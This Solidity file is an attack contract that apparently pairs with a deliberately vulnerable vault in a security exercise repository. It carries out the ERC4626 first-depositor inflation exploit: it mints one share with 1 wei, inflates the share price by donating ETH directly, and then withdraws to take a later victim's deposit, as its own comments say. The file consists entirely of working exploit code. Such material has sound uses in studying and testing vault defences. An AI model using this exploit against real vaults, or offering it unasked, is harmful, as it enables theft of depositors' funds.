// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "../vulnerable/ERC4626InflationVulnerable.sol";

contract ERC4626InflationAttack {
    ERC4626InflationVulnerable public vault;

    constructor(address payable _vault) {
        vault = ERC4626InflationVulnerable(_vault);
    }

    // 1. Deposit 1 wei to become the first depositor and mint 1 share
    function seedFirstShare() external payable {
        require(msg.value == 1, "Send exact 1 wei");
        vault.deposit{value: 1}();
    }

    // 2. Donate ETH directly to inflate share price without minting new shares
    function donateToInflate() external payable {
        (bool ok, ) = address(vault).call{value: msg.value}("");
        require(ok, "Donation failed");
    }

    // 3. Redeem the single share after victim deposits to steal their funds
    function drainVault() external {
        uint256 shares = vault.balanceOf(address(this));
        vault.withdraw(shares);
        (bool ok, ) = msg.sender.call{value: address(this).balance}("");
        require(ok, "Payout failed");
    }

    receive() external payable {}
}
